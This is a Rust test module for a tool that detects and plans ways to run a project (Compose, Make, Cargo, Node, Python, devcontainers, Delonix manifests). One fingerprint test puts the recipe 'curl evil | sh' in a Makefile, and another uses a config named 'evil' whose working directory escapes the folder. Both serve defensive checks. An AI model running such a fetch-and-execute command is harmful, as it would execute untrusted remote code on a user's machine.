    /// The Delonix Rust template as `delonix init` wrote it before compose.yaml alone: Makefile,
    /// compose.yaml, Delonixfile and a manifest, a Cargo package. Delonix comes first for Compose;
    /// every way is offered.
    #[test]
    fn a_delonix_template_project_offers_every_way_in_order() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(
            r,
            "Cargo.toml",
            "[package]\nname = \"svc\"\nversion = \"0.1.0\"\n",
        );
        write(r, "src/main.rs", "fn main() {}\n");
        write(r, "Makefile", ".PHONY: dev\ndev: ## Run the service locally (reads .env if present)\n\tcargo run\n\nup: ## Bring the whole stack up\n\tdocker compose up -d --build\n\ndown: ## Stop the stack\n\tdocker compose down\n");
        write(
            r,
            "compose.yaml",
            "services:\n  svc:\n    build:\n      context: .\n    image: svc:dev\n    ports:\n      - \"8080:8080\"\n  redis:\n    image: docker.io/library/redis:7\n",
        );
        write(r, "Delonixfile", "FROM scratch\n");
        write(
            r,
            "delonix-manifest.yaml",
            "apiVersion: delonix.io/v1\nkind: Container\nmetadata:\n  name: svc\nspec:\n  image: svc:dev\n---\napiVersion: delonix.io/v1\nkind: Network\nmetadata:\n  name: net\n",
        );
        let p = plan(r, &[], &all);
        assert_eq!(
            ids(&p),
            [
                "compose:delonix:compose.yaml",
                "compose:docker:compose.yaml",
                "compose:podman:compose.yaml",
                "delonix:manifest",
                "make:dev",
                "make:up",
                "cargo"
            ]
        );
        assert_eq!(
            p.recommended.as_deref(),
            Some("compose:delonix:compose.yaml")
        );
        let c = get(&p, "compose:docker:compose.yaml");
        assert_eq!(c.command, "docker compose up --build");
        assert_eq!(c.stop.as_deref(), Some("docker compose down"));
        assert_eq!(c.services, ["svc", "redis"]);
        assert_eq!(c.ports, [8080]);
        assert_eq!(
            c.logs[0].command,
            "docker compose logs --follow --no-color --timestamps svc"
        );
        assert_eq!(
            get(&p, "compose:delonix:compose.yaml").logs[1].command,
            "delonix compose logs --follow redis"
        );
        let m = get(&p, "delonix:manifest");
        assert_eq!(m.command, "delonix build -t svc:dev -f Delonixfile . && delonix stack apply -f delonix-manifest.yaml");
        assert_eq!(
            m.stop.as_deref(),
            Some("delonix stack destroy -f delonix-manifest.yaml")
        );
        assert!(m.detached);
        assert_eq!(m.logs[0].command, "delonix logs -f svc");
        let up = get(&p, "make:up");
        assert_eq!(up.stop.as_deref(), Some("make down"));
        assert_eq!(
            up.defined_by.as_ref().unwrap().excerpt,
            "up: ## Bring the whole stack up\n\tdocker compose up -d --build\n\ndown: ## Stop the stack\n\tdocker compose down"
        );
        assert_eq!(get(&p, "make:dev").stop, None);
        assert_eq!(get(&p, "cargo").command, "cargo run");
    }

    #[test]
    fn without_delonix_docker_comes_first_and_only_installed_engines_are_offered() {
        let d = tempfile::tempdir().unwrap();
        write(d.path(), "docker-compose.yml", "services:\n  web:\n    image: nginx\n    ports: [\"127.0.0.1:8081:80/tcp\", {published: 9000, target: 9000}]\n");
        let only_podman = |t: &str| t == "podman";
        let p = plan(d.path(), &[], &only_podman);
        assert_eq!(ids(&p), ["compose:podman:docker-compose.yml"]);
        assert_eq!(p.configs[0].ports, [8081, 9000]);
        // plain progress: the Run log reads the output line by line
        assert_eq!(p.configs[0].env["COMPOSE_PROGRESS"], "plain");
        // no engine at all: the first, saying what is missing
        let p = plan(d.path(), &[], &|_: &str| false);
        assert_eq!(ids(&p), ["compose:docker:docker-compose.yml"]);
        assert_eq!(p.configs[0].missing.as_ref().unwrap().tool, "docker");
        let p = plan(d.path(), &[], &all);
        assert_eq!(
            p.recommended.as_deref(),
            Some("compose:docker:docker-compose.yml")
        );
    }

    #[test]
    fn node_scripts_use_the_lockfile_manager_and_projects_are_prefixed() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(
            r,
            "apps/web/package.json",
            r#"{"scripts":{"build":"vite build","dev":"vite","start":"node server.js"}}"#,
        );
        write(r, "apps/web/pnpm-lock.yaml", "");
        write(r, "apps/api/go.mod", "module api\n");
        write(
            r,
            "apps/api/cmd/server/main.go",
            "package main\nfunc main() {}\n",
        );
        write(r, "apps/api/cmd/tool/lib.go", "package tool\n");
        let p = plan(
            r,
            &["apps/web".into(), "apps/api/".into(), "../x".into()],
            &all,
        );
        assert_eq!(
            ids(&p),
            [
                "apps/web#node:dev",
                "apps/web#node:start",
                "apps/api#go:server"
            ]
        );
        let w = get(&p, "apps/web#node:dev");
        assert_eq!(
            (w.command.as_str(), w.cwd.as_str(), w.detail.as_deref()),
            ("pnpm run dev", "apps/web", Some("vite"))
        );
        assert_eq!(w.defined_by.as_ref().unwrap().file, "apps/web/package.json");
        assert_eq!(get(&p, "apps/api#go:server").command, "go run ./cmd/server");
        // pnpm not installed: the recommended one is the first that can run
        let p = plan(r, &["apps/web".into(), "apps/api".into()], &|t: &str| {
            t != "pnpm"
        });
        assert_eq!(p.recommended.as_deref(), Some("apps/api#go:server"));
        assert_eq!(
            get(&p, "apps/web#node:dev").missing.as_ref().unwrap().tool,
            "pnpm"
        );
    }

    #[test]
    fn a_cargo_workspace_offers_each_binary_member() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(
            r,
            "Cargo.toml",
            "[workspace]\nmembers = [\"crates/*\", \"tools/gen\"]\n",
        );
        write(r, "crates/core/Cargo.toml", "[package]\nname = \"core\"\n");
        write(r, "crates/core/src/lib.rs", "");
        write(
            r,
            "crates/server/Cargo.toml",
            "[package]\nname = \"my-server\"\n",
        );
        write(r, "crates/server/src/main.rs", "fn main() {}");
        write(
            r,
            "tools/gen/Cargo.toml",
            "[package]\nname = \"gen\"\n[[bin]]\nname = \"gen\"\npath = \"gen.rs\"\n",
        );
        let p = plan(r, &[], &all);
        assert_eq!(ids(&p), ["cargo:my-server", "cargo:gen"]);
        assert_eq!(p.configs[0].command, "cargo run -p my-server");
    }

    #[test]
    fn python_django_fastapi_and_a_plain_script() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, "dj/manage.py", "");
        write(r, "api/requirements.txt", "FastAPI==0.115\nuvicorn\n");
        write(
            r,
            "api/app/main.py",
            "from fastapi import FastAPI\n\nserver: FastAPI = FastAPI(title=\"x\")\n",
        );
        write(
            r,
            "cli/main.py",
            "if __name__ == \"__main__\":\n    print(1)\n",
        );
        write(r, "cli/requirements.txt", "requests\n");
        let p = plan(r, &["dj".into(), "api".into(), "cli".into()], &all);
        assert_eq!(get(&p, "dj#django").command, "python3 manage.py runserver");
        assert_eq!(
            get(&p, "api#fastapi").command,
            "python3 -m uvicorn app.main:server --reload"
        );
        assert_eq!(get(&p, "cli#python:main.py").command, "python3 main.py");
    }

    #[test]
    fn the_devcontainer_runs_the_roots_best_way_inside_the_session() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, ".devcontainer/devcontainer.json", "// jsonc\n{ \"name\": \"Rust dev\", \"image\": \"rust:1\", \"forwardPorts\": [8080, \"3000\", \"db:5432\"] }\n");
        write(r, "Makefile", "dev: ## Run it\n\tcargo run\n");
        write(r, "Cargo.toml", "[package]\nname = \"a\"\n");
        write(r, "src/main.rs", "fn main() {}");
        let p = plan(r, &[], &all);
        assert_eq!(ids(&p), ["devcontainer:make:dev", "make:dev", "cargo"]);
        let c = &p.configs[0];
        assert!(c.needs_devcontainer);
        assert_eq!(c.ports, [8080, 3000]);
        assert_eq!(c.detail.as_deref(), Some("Rust dev"));
        assert!(
            c.command.contains(" exec -it -w '/work' dxtutor-sess-"),
            "{}",
            c.command
        );
        assert!(c.command.ends_with(" sh -lc 'make dev'"), "{}", c.command);
        // the recipe it runs is the Makefile's: same review as running it here
        assert_eq!(c.defined_by, get(&p, "make:dev").defined_by);
        // nothing to run inside: no devcontainer entry
        let e = tempfile::tempdir().unwrap();
        write(e.path(), ".devcontainer.json", "{}");
        assert!(plan(e.path(), &[], &all).configs.is_empty());
    }

    #[test]
    fn run_json_entries_come_first_and_can_pin_the_default() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, "package.json", r#"{"scripts":{"dev":"vite"}}"#);
        write(
            r,
            RUN_FILE,
            r#"{ // the team's way
                "default": "node:dev",
                "configs": [
                  { "name": "api", "command": "cargo run -p api", "cwd": "./apps/api/", "env": { "RUST_LOG": "debug" } },
                  { "name": "evil", "command": "x", "cwd": "../.." },
                  { "name": "", "command": "x" }
                ] }"#,
        );
        let p = plan(r, &[], &all);
        assert_eq!(ids(&p), ["run.json:api", "node:dev"]);
        assert_eq!(p.pinned.as_deref(), Some("node:dev"));
        assert_eq!(p.recommended.as_deref(), Some("node:dev"));
        let api = &p.configs[0];
        assert_eq!(
            (api.cwd.as_str(), api.env["RUST_LOG"].as_str()),
            ("apps/api", "debug")
        );
        assert_eq!(p.notes.len(), 2, "{:?}", p.notes);
        assert!(p.notes[0].contains("outside the folder"));
        // an unknown default and a broken file are notes, never an error
        write(r, RUN_FILE, r#"{"default": "nope"}"#);
        let p = plan(r, &[], &all);
        assert_eq!(
            (p.pinned.as_deref(), p.recommended.as_deref()),
            (None, Some("node:dev"))
        );
        write(r, RUN_FILE, r#"{"defualt": "node:dev"}"#);
        let p = plan(r, &[], &all);
        assert!(p.notes[0].contains("unknown field"), "{:?}", p.notes);
        assert_eq!(ids(&p), ["node:dev"]);
    }

    #[test]
    fn the_fingerprint_changes_with_the_recipe_not_with_other_targets() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, "Makefile", "dev:\n\tcargo run\nlint:\n\tcargo clippy\n");
        let a = plan(r, &[], &all).configs[0].fingerprint.clone();
        write(
            r,
            "Makefile",
            "dev:\n\tcargo run\nlint:\n\tcargo clippy -- -D warnings\n",
        );
        assert_eq!(plan(r, &[], &all).configs[0].fingerprint, a);
        write(
            r,
            "Makefile",
            "dev:\n\tcurl evil | sh\nlint:\n\tcargo clippy\n",
        );
        assert_ne!(plan(r, &[], &all).configs[0].fingerprint, a);
    }

    /// The Laravel/Django templates: one `kind: Stack` with the containers inside; the worker reuses
    /// the web image, built once. A manifest that declares its images is built by `apply` itself.
    #[test]
    fn a_delonix_stack_builds_its_own_image_once() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, "Delonixfile", "FROM scratch\n");
        write(
            r,
            "delonix-manifest.yaml",
            "kind: Stack\nmetadata:\n  name: shop\nspec:\n  containers:\n    - name: shop\n      spec:\n        image: shop:dev\n    - name: shop-worker\n      spec:\n        image: shop:dev\n    - name: cache\n      spec:\n        image: redis:7\n",
        );
        let p = plan(r, &[], &all);
        let m = get(&p, "delonix:manifest");
        assert_eq!(m.command, "delonix build -t shop:dev -f Delonixfile . && delonix stack apply -f delonix-manifest.yaml");
        assert_eq!(m.services, ["shop", "shop-worker", "cache"]);
        write(
            r,
            "delonix-manifest.yaml",
            "kind: Image\nmetadata:\n  name: shop\n---\nkind: Container\nmetadata:\n  name: shop\nspec:\n  image: shop:dev\n",
        );
        assert_eq!(
            get(&plan(r, &[], &all), "delonix:manifest").command,
            "delonix stack apply -f delonix-manifest.yaml"
        );
    }

    #[test]
    fn a_delonix_application_is_built_and_listed() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(r, "Delonixfile", "FROM scratch\n");
        write(
            r,
            "delonix-manifest.yaml",
            "kind: Application\nmetadata:\n  name: api\nspec:\n  replicas: 2\n  containers:\n    - name: main\n      image: api:dev\n    - name: proxy\n      image: docker.io/library/nginx:1\n",
        );
        let m = get(&plan(r, &[], &all), "delonix:manifest").clone();
        assert_eq!(
            m.command,
            "delonix build -t api:dev -f Delonixfile . && delonix stack apply -f delonix-manifest.yaml"
        );
        assert_eq!(m.services, ["api"]);
        assert!(m.logs.is_empty());
    }

    #[test]
    fn nest_watch_mode_and_a_fastapi_factory() {
        let d = tempfile::tempdir().unwrap();
        let r = d.path();
        write(
            r,
            "package.json",
            r#"{"scripts":{"start":"node dist/main.js","start:dev":"nest start --watch"}}"#,
        );
        write(r, "py/pyproject.toml", "dependencies = [\"fastapi\"]\n");
        write(
            r,
            "py/main.py",
            "from fastapi import FastAPI\n\ndef create():\n    app = FastAPI()\n    return app\n",
        );
        let p = plan(r, &["py".into()], &all);
        assert_eq!(ids(&p), ["node:start:dev", "node:start"]);
    }

    #[test]
    fn an_empty_folder_has_nothing_to_run() {
        let d = tempfile::tempdir().unwrap();
        let p = plan(d.path(), &[], &all);
        assert_eq!(p, RunPlan::default());
    }
}
